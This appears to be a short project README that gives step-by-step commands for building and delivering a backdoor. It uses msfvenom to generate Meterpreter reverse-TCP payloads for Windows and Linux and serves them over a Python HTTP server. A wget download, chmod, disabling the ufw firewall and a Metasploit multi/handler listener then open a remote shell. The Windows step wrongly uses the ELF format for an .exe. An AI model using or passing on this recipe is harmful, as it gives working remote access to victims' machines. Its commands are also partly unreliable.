# Basic-Backdoor-Project (For Windows)

# Procedure:

# For Windows:
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.29.10 LPORT=4444 -f elf > backdoor.exe


python3 -m http.server 8080


msfconsole

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.29.10
set LPORT 4444
exploit


Run the server address in the Browser to download the exe file and Run exe file

After runninng in Kali

sysinfo

ls
```

# For Linux:
```
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.29.10 LPORT=4444 -f elf > backdoor.elf


python3 -m http.server 8080

wget http://192.168.29.10:8080/backdoor.elf
chmod +x backdoor.elf  # Make it executable


msfconsole

use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.29.10
set LPORT 4444
exploit


sudo ufw disable

./backdoor.elf

ls
```
# Output:

<img width="1920" height="1080" alt="Screenshot (350)" src="https://github.com/user-attachments/assets/88b566ec-efdf-4bf0-9398-e9f166c9ab1f" />

<img width="1920" height="1080" alt="Screenshot (351)" src="https://github.com/user-attachments/assets/9f313c17-45c9-4b38-a7dc-d836be970bba" />

